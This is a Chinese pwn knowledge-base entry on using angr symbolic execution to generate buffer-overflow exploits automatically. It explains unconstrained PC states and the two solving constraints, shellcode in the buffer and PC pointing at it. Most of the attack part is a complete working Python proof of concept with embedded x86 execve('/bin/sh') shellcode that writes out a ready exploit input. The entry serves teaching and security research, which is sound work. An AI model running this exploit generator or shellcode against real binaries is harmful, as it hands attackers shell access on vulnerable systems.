---
id: binary-pwn-angr-symbolic-aeg-buffer-overflow-constraint-solve
title: angr 符号执行自动生成缓冲区溢出 exploit：unconstrained 状态 PC 全符号化 + shellcode 入缓冲区/PC 指向缓冲区双约束求解 stdin
type: scenario
domain: binary
path: binary/pwn
technique: angr-symbolic-execution-aeg-constraint-solve
tags:
- pwn
- angr
- symbolic-execution
- aeg
- buffer-overflow
- constraint-solving
- shellcode
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1219
  verified_at: '2026-12-14T05:51:18+08:00'
  notes: 已对照原文核对：unconstrained状态PC全符号化判定、symbolic buffer定位、shellcode入缓冲区与PC指向缓冲区双约束、posix.dumps求解stdin；PoC补全find_symbolic_buffer辅助函数；原文无版本信息、无图片
url: /docs/binary/pwn/binary-pwn-angr-symbolic-aeg-buffer-overflow-constraint-solve/
draft: false
kb_aliases:
- angr 自动利用生成
- AEG 符号执行
- 符号执行生成 exploit
- unconstrained 状态
- posix.dumps 求解输入
---

## 一句话结论

对存在简单缓冲区溢出、NX 关闭且可放置 shellcode 的程序，可用 angr 符号执行自动生成 exploit：先探索路径直到出现 PC 完全符号化的 unconstrained 状态（控制流可劫持），再定位一段连续的符号化输入缓冲区，添加"该内存内容等于 shellcode"与"PC 等于该缓冲区地址"两条约束，最后用 `posix.dumps(0)` 求解 stdin，得到可直接打通的输入（shellcode + 填充 + shellcode 地址）。

## 原理

- 符号执行把 stdin 的每个字节建模为符号变量，程序在这些符号值上"执行"；当返回地址或函数指针被符号输入覆盖并发生 ret/call 时，PC 变成由输入字节拼成的符号表达式，angr 将其归类为 unconstrained 状态（指令指针由用户数据控制）。
- 判断可利用：逐位检查 `state.regs.pc` 是否完全符号化（每一位都是符号值），是则说明攻击者可任意控制下一跳。
- AEG 的核心是把利用技术表达成约束：本场景（NX off、shellcode 可放在全局输入缓冲区、函数指针可被溢出覆盖）对应两条约束——缓冲区内存 == shellcode 位向量、PC == 缓冲区地址；求解器求出一组满足约束的输入字节，即自动生成的 exploit。
- 定位 shellcode 落点：用 `state.solver.get_variables('file', stdin.ident)` 取 stdin 符号变量，再用 `memory.addrs_for_name` 得到承载这些符号字节的地址集合，找一段长度连续、可容纳 shellcode 的区间（symbolic buffer）。
- 与人工利用的对应关系：unconstrained 状态对应"溢出覆盖了控制流"；约束对应"把 shellcode 写进去并让 PC 指向它"；求解结果就是人工 exp 里的 payload 布局。

## 触发条件

- 目标二进制存在缓冲区溢出且能被符号执行完整建模（无复杂系统调用/加密混淆，路径规模可控）；
- NX 关闭（shellcode 可执行）或可把约束改为 ROP 链地址；
- 溢出可覆盖返回地址/函数指针，且存在一段由输入控制、地址可确定的连续内存（如全局 .bss 输入缓冲区）；
- 程序不启用 PIE 或符号执行环境下地址固定，便于把 PC 约束到缓冲区地址。

## 利用步骤

1. `angr.Project(binary)` 加载；`entry_state(add_options={REVERSE_MEMORY_NAME_MAP, TRACK_ACTION_HISTORY})` 保留符号变量与地址映射、记录路径动作；`simulation_manager(es, save_unconstrained=True)` 保存无约束状态。
2. 循环 `sm.step()`，一旦 `sm.unconstrained` 非空，对每个状态检查 `pc` 是否完全符号化（逐 bit `state.solver.symbolic(pc[i])`）；不是则 `sm.drop(stash='unconstrained')` 继续探索。
3. 对可利用状态调用 `find_symbolic_buffer(ep, len(shellcode))`：收集 stdin 符号变量所在地址，找连续区间。
4. 对每个候选缓冲区 `memory.load(buf_addr, len(shellcode))`，构造 `BVV(shellcode)`，用 `ep.satisfiable(extra_constraints=(memory == sc_bvv, ep.regs.pc == buf_addr))` 检查可满足性；可满足则 `add_constraints` 加入这两条约束。
5. `ep.posix.dumps(0)` 求解 stdin 字节，写文件即得 exploit；用 `(cat exploit; echo cmd) | ./binary` 验证拿到 shell/命令回显。

## PoC

```python
import angr, claripy
binary = './demo_bin'
p = angr.Project(binary)
es = p.factory.entry_state(add_options={angr.options.REVERSE_MEMORY_NAME_MAP,
                                        angr.options.TRACK_ACTION_HISTORY})
sm = p.factory.simulation_manager(es, save_unconstrained=True)

def fully_symbolic(state, var):
    return all(state.solver.symbolic(var[i]) for i in range(state.arch.bits))

ep = None
while ep is None:
    sm.step()
    for u in sm.unconstrained:
        if fully_symbolic(u, u.regs.pc):
            ep = u; break
    else:
        sm.drop(stash='unconstrained')

shellcode = b'\x6a\x68\x68\x2f\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\x6a\x0b\x58\x99\xcd\x80'

def find_symbolic_buffer(state, length):
    stdin = state.posix.stdin
    addrs = []
    for _, symbol in state.solver.get_variables('file', stdin.ident):
        addrs.extend(state.memory.addrs_for_name(next(iter(symbol.variables))))
    for a in addrs:
        if all(a + i in addrs for i in range(length)):
            yield a

for buf_addr in find_symbolic_buffer(ep, len(shellcode)):
    memory = ep.memory.load(buf_addr, len(shellcode))
    sc = ep.solver.BVV(shellcode)
    if ep.satisfiable(extra_constraints=(memory == sc, ep.regs.pc == buf_addr)):
        ep.add_constraints(memory == sc, ep.regs.pc == buf_addr)
        break
open(binary + '-exploit', 'wb').write(ep.posix.dumps(0))
```

## 变体与关联

- 漏洞类型变化时替换约束：ret2libc/ROP 把"PC == 缓冲区"改为"栈布局满足 gadget 链"；格式化字符串把约束建在写原语上。
- 与 [[code-analysis-dynamic-tracing-timeplayer-symbolic-taint-driver-controlcode]] 类动态符号化思路互补；与 Ponce 等 IDA 插件符号执行解输入校验相比，本手法目标是自动生成完整 exploit 输入。
- 路径爆炸时用 veritesting、路径裁剪、`sm.explore(find=...)` 定向搜索；真实目标需先处理 ASLR/泄漏（约束中加入泄漏值符号化）。

## 检测与防御

- 加固：NX/ASLR/PIE/Canary 全开会增加符号执行建模难度与约束规模；边界检查消除溢出根因。
- 防御：对自动化利用的检测意义有限，重点在消除溢出与内存破坏；对攻击者而言 AEG 也受路径爆炸与系统调用建模限制。
